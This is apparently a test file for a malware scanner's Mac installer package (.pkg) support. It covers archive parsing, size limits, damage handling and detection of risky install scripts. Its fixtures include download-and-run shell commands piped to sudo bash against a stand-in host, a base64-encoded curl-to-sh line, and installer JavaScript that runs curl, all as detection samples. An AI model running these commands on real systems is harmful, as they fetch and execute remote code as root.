"""Mac installer packages (.pkg): the xar reader, the cpio Payload and Scripts inside, and the
package's own warning signs. Every sample is built here (see samples.build_pkg) and runs nothing."""
import gzip
import random
import zlib

import pytest

from zscan import analysis, macpkg
from zscan.archives import Budget, Limits, iter_members
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from samples import (EICAR, build_cpio, build_macho, build_pbzx, build_pkg, build_xar, certificate_standin,
                     make_zip)

TOOL = "Applications/Tool.app/Contents/MacOS/Tool"
INSTALLER = "Developer ID Installer: Example Ltd (ABCDE12345)"


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False), own_hashes=frozenset())


def names(data, limits=None):
    return [(m.name, m.data if m.data is not None else m.note) for m in macpkg.members(data, Budget(limits or Limits()))]


def titles(data):
    return {f.title: f for f in macpkg.package_findings(data)}


def scan(scanner, tmp_path, data, name="tool.pkg"):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


# ---------------------------------------------------------------- reading

def test_types_are_recognised():
    assert analysis.detect_type(build_pkg()) == "xar"
    assert analysis.detect_type(build_cpio([("./a", b"x")])) == "cpio"
    assert analysis.detect_type(build_cpio([("./a", b"x")], fmt="newc")) == "cpio"
    assert analysis.detect_type(build_pbzx(build_cpio([("./a", b"x")]))) == "pbzx"


@pytest.mark.parametrize("encoding", ["gzip", "bzip2", "xz", "none"])
def test_every_xar_encoding(encoding):
    data = build_xar({"docs/readme.txt": b"hello", "bin/tool": b"\x7fELF" + b"\0" * 300}, encoding=encoding)
    assert names(data) == [("docs/readme.txt", b"hello"), ("bin/tool", b"\x7fELF" + b"\0" * 300)]


def test_gzip_style_accepts_real_gzip_and_raw_deflate():
    """xar's "application/x-gzip" is a zlib stream, but other writers put real gzip or bare deflate there."""
    decode = macpkg._decoder("application/x-gzip")
    for packed in (zlib.compress(b"hello"), gzip.compress(b"hello"), zlib.compress(b"hello")[2:-4]):
        assert decode(packed, 100) == b"hello"
    with pytest.raises(ValueError):
        decode(b"not compressed at all", 100)


@pytest.mark.parametrize("compression", ["gzip", "pbzx", "none"])
@pytest.mark.parametrize("fmt", ["odc", "newc"])
def test_payload_and_scripts_are_unpacked(compression, fmt):
    app = build_macho()
    data = build_pkg({TOOL: app, "Library/LaunchDaemons/com.example.tool.plist": b"<plist/>"},
                     {"postinstall": b"#!/bin/sh\nexit 0\n", "helper.sh": b"echo hi\n"},
                     compression=compression, fmt=fmt)
    got = dict(names(data))
    assert got[f"Payload/{TOOL}"] == app
    assert got["Payload/Library/LaunchDaemons/com.example.tool.plist"] == b"<plist/>"
    assert got["Scripts/postinstall"] == b"#!/bin/sh\nexit 0\n" and got["Scripts/helper.sh"] == b"echo hi\n"
    assert "Payload" not in got and "Scripts" not in got      # unpacked, not handed on as blobs
    assert "Payload/Applications" not in got                  # folders are not members


def test_product_package_with_component():
    data = build_pkg({TOOL: b"tool"}, product=True)
    got = dict(names(data))
    assert set(got) == {"Distribution", "tool.pkg/Bom", "tool.pkg/PackageInfo", f"tool.pkg/Payload/{TOOL}"}


def test_cpio_and_pbzx_on_their_own():
    cpio = build_cpio([(".", None), ("./etc", None), ("./etc/x.conf", b"a=1\n"), ("./bin/run", b"#!/bin/sh\n")])
    for data in (cpio, build_pbzx(cpio), build_pbzx(cpio, chunk=7), build_pbzx(cpio, stored=True)):
        kind = analysis.detect_type(data)
        got = [(m.name, m.data) for m in iter_members(data, kind, Budget(Limits()))]
        assert got == [("etc/x.conf", b"a=1\n"), ("bin/run", b"#!/bin/sh\n")]


def test_member_names_keep_their_tricks_visible():
    """Paths climbing out of the folder are kept as written, so the archive check sees them."""
    data = build_xar({"../../Library/LaunchAgents/x.plist": b"<plist/>"})
    assert names(data)[0][0] == "../../Library/LaunchAgents/x.plist"


# ---------------------------------------------------------------- limits and damage

def test_bomb_claimed_by_the_table_of_contents():
    data = build_xar({"big": b"\0" * 1000}, sizes={"big": 3 << 30})
    m = next(macpkg.members(data, Budget(Limits())))
    assert m.bomb == 3 and "3.0 GiB" in m.note and m.data is None


def test_members_beyond_the_limits():
    big = bytes(range(256)) * 100
    data = build_xar({"a": big, "b": b"small"})
    assert names(data, Limits(max_member_bytes=1000)) == [
        ("a", "larger than 1000 bytes or the archive size budget, skipped"), ("b", b"small")]
    assert names(data, Limits(max_members=1))[0][1].startswith("only the first 1 of 2 files")
    many = build_cpio([(f"./f{i}", b"x") for i in range(30)])
    got = [(m.name, m.note) for m in macpkg.cpio_members(many, "Payload", Budget(Limits(max_members=10)))]
    assert got[-1] == ("", "only the first 10 files of Payload scanned") and len(got) == 11


def test_cpio_bomb_stops_at_the_work_limit():
    """A small pbzx Payload that unpacks to a lot: reading stops at the work limit."""
    cpio = build_cpio([(f"./f{i}", b"\0" * (4 << 20)) for i in range(20)])
    payload = build_pbzx(cpio, chunk=1 << 22)
    assert len(payload) < len(cpio) // 100
    got = list(macpkg.cpio_members(payload, "Payload", Budget(Limits(max_work_bytes=32 << 20))))
    assert got[-1].note.startswith("Payload: stopped after unpacking")
    assert sum(len(m.data or b"") for m in got) <= 32 << 20


def test_empty_entries_count_as_work():
    cpio = build_cpio([(f"./d{i}", None) for i in range(5000)])
    got = list(macpkg.cpio_members(cpio, "Payload", Budget(Limits(max_work_bytes=100_000))))
    assert got and got[-1].note.startswith("Payload: stopped after unpacking")


def test_budget_is_shared_with_the_rest_of_the_scan():
    data = build_pkg({f"f{i}": bytes([i]) * 4000 for i in range(5)}, compression="none")
    budget = Budget(Limits(max_total_bytes=10_000))
    got = [(m.name, m.note) for m in macpkg.members(data, budget)]
    skipped = [n for n, note in got if note and "budget" in note]
    assert skipped and budget.used <= 10_000


def test_doctype_is_refused():
    laughs = (b'<!DOCTYPE xar [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">'
              b'<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]>\n')
    data = build_xar({"a": b"x"}, doctype=laughs)
    assert names(data) == [("", "unreadable xar archive: table of contents declares a DTD")]
    assert macpkg.package_findings(data) == []


@pytest.mark.parametrize("damage, message", [
    (lambda d: d[:40], "the table of contents lies outside the file"),
    (lambda d: d[:28] + b"\0" * (len(d) - 28), "does not decompress"),
    (lambda d: d[:4] + b"\0\x1c\0\x01" + b"\0" * 8 + b"\x7f" + b"\0" * 7 + d[24:], "table of contents claims"),
])
def test_damaged_table_of_contents(damage, message):
    got = names(damage(build_pkg()))
    assert len(got) == 1 and got[0][0] == "" and message in got[0][1]


def test_member_data_past_the_end_and_unknown_methods():
    data = build_xar({"a": b"x" * 100, "b": b"y" * 100}, encoding="none")
    assert names(data[:-50])[1] == ("b", "its data lies past the end of the file")
    odd = build_xar({"a": b"x"}, encodings={"a": "application/x-made-up"})
    assert names(odd) == [("a", "stored with an unknown method (application/x-made-up), not unpacked")]
    bad = build_xar({"a": b"x" * 100}, encodings={"a": "application/x-bzip2-but-not-really"})
    assert names(bad)[0][1].startswith("unreadable")


def test_damaged_cpio():
    cpio = build_cpio([("./a", b"hello"), ("./b", b"world")])
    assert [(m.name, m.data or m.note) for m in macpkg.cpio_members(cpio[:82], "P", Budget(Limits()))] == \
        [("P/a", "cut off")]
    broken = cpio[:76 + 4 + 5] + b"XXXXXX" + cpio[76 + 4 + 5 + 6:]
    got = [(m.name, m.data or m.note) for m in macpkg.cpio_members(broken, "P", Budget(Limits()))]
    assert got == [("P/a", b"hello"), ("P/", "damaged cpio header, the rest is not unpacked")]
    assert [m.note for m in macpkg.cpio_members(b"garbage", "P", Budget(Limits()))] == \
        ["not a cpio archive, not unpacked"]


def test_fuzzed_packages_never_crash():
    rng = random.Random(7)
    good = build_pkg({TOOL: build_macho()}, {"postinstall": b"#!/bin/sh\ncurl -s https://example.invalid | sh\n"},
                     product=True, compression="pbzx")
    for _ in range(300):
        data = bytearray(good)
        for _ in range(rng.randint(1, 8)):
            data[rng.randrange(len(data))] = rng.randrange(256)
        list(macpkg.members(bytes(data), Budget(Limits())))
        macpkg.package_findings(bytes(data))
    for cut in range(0, len(good), max(1, len(good) // 97)):
        list(macpkg.members(good[:cut], Budget(Limits())))
        macpkg.package_findings(good[:cut])


# ---------------------------------------------------------------- the package's own warning signs

def test_ordinary_package():
    found = titles(build_pkg({TOOL: b"tool"}, {"postinstall": b"#!/bin/sh\n/usr/bin/killall -HUP Dock\n"}))
    assert list(found) == ["Mac installer package"]
    assert found["Mac installer package"].severity == 1
    assert found["Mac installer package"].detail == "not signed; runs scripts as root while installing: postinstall"


def test_signed_product_package():
    data = build_pkg({TOOL: b"tool"}, product=True, certificates=[
        certificate_standin(INSTALLER), certificate_standin("Developer ID Certification Authority", "Apple Root CA"),
        certificate_standin("Apple Root CA", "Apple Root CA")])
    assert titles(data)["Mac installer package"].detail == f"signed by {INSTALLER} (certificate not checked)"


def test_xar_that_is_not_a_package():
    assert macpkg.package_findings(build_xar({"readme.txt": b"hello"})) == []
    assert macpkg.package_findings(b"not xar at all") == []


def test_installer_javascript_that_runs_programs():
    found = titles(build_pkg(product=True, script=(
        "function InstallationCheck() {\n"
        "  system.run('/bin/bash', '-c', 'curl -s https://example.invalid/agent -o /tmp/agent');\n"
        "  return true;\n}")))
    f = found["Installer JavaScript runs programs when the package is opened"]
    assert f.severity == 4 and "before you agree to install" in f.detail
    mild = titles(build_pkg(product=True, script="function InstallationCheck() { system.run('/usr/bin/true'); }"))
    assert mild["Installer JavaScript runs programs when the package is opened"].severity == 3
    plain = titles(build_pkg(product=True, script=(
        "function InstallationCheck() { return system.compareVersions(system.version.ProductVersion, '11.0') >= 0; }")))
    assert list(plain) == ["Mac installer package"]


@pytest.mark.parametrize("script", [
    b"#!/bin/sh\ncurl -fsSL https://example.invalid/i.sh | sudo bash\n",
    b"#!/bin/bash\ncurl -s https://example.invalid/a -o /Users/Shared/a\nchmod +x /Users/Shared/a\n/Users/Shared/a &\n",
    b"#!/bin/zsh\nwget -q -O /tmp/u https://example.invalid/u && chmod 755 /tmp/u && /tmp/u\n",
])
def test_install_script_that_downloads_and_runs(script):
    found = titles(build_pkg(scripts={"postinstall": script}))
    assert found["Install script downloads and runs code as root"].severity == 3
    assert found["Install script downloads and runs code as root"].detail == "postinstall"


def test_download_without_running_is_not_flagged():
    found = titles(build_pkg(scripts={"postinstall": b"#!/bin/sh\ncurl -s -o /tmp/version.txt https://example.invalid/v\n"}))
    assert "Install script downloads and runs code as root" not in found


def test_install_script_with_encoded_commands():
    found = titles(build_pkg(scripts={"preinstall": b"#!/bin/sh\necho 'Y3VybCAtcyBodHRwczovL2V4YW1wbGUuaW52YWxpZC94IHwgc2g=' "
                                                    b"| base64 -D | sh\n"}))
    assert found["Install script runs commands it carries encoded"].detail == "preinstall"


# ---------------------------------------------------------------- scanning

def test_scanning_a_package(scanner, tmp_path):
    plist = (b'<?xml version="1.0" encoding="UTF-8"?>\n<plist version="1.0"><dict>'
             b"<key>Label</key><string>com.example.updater</string>"
             b"<key>ProgramArguments</key><array><string>/Users/Shared/.updater/updater</string></array>"
             b"<key>RunAtLoad</key><true/></dict></plist>\n")
    data = build_pkg({TOOL: build_macho(), "Library/LaunchDaemons/com.example.updater.plist": plist},
                     {"postinstall": b"#!/bin/sh\nlaunchctl load /Library/LaunchDaemons/com.example.updater.plist\n"},
                     product=True, compression="pbzx")
    rep = scan(scanner, tmp_path, data)
    assert rep.file_type == "xar" and rep.verdict == "suspicious"
    assert rep.findings[-1].title == "Mac installer package"
    children = {c.path.split("!", 1)[1]: c for c in rep.children}
    assert children[f"tool.pkg/Payload/{TOOL}"].file_type == "macho"
    daemon = children["tool.pkg/Payload/Library/LaunchDaemons/com.example.updater.plist"]
    assert [f.title for f in daemon.findings] == ["Launch item starts a program from a temporary or shared folder"]
    assert children["tool.pkg/Scripts/postinstall"].verdict == "clean"


def test_malware_in_the_payload_makes_the_package_malicious(scanner, tmp_path):
    rep = scan(scanner, tmp_path, build_pkg({"usr/local/bin/tool": EICAR}))
    assert rep.verdict == "malicious"
    assert any(c.path.endswith("!Payload/usr/local/bin/tool") and c.verdict == "malicious" for c in rep.children)


def test_package_inside_a_zip(scanner, tmp_path):
    rep = scan(scanner, tmp_path, make_zip({"Tool.pkg": build_pkg({"usr/local/bin/tool": EICAR})}), "tool.zip")
    assert rep.verdict == "malicious"
    assert rep.children[0].file_type == "xar"


def test_package_findings_in_the_report(scanner, tmp_path):
    data = build_pkg(scripts={"postinstall": b"#!/bin/sh\ncurl -fsSL https://example.invalid/i.sh | bash\n"})
    rep = scan(scanner, tmp_path, data)
    assert "Install script downloads and runs code as root" in [f.title for f in rep.findings]
    assert rep.verdict == "suspicious"
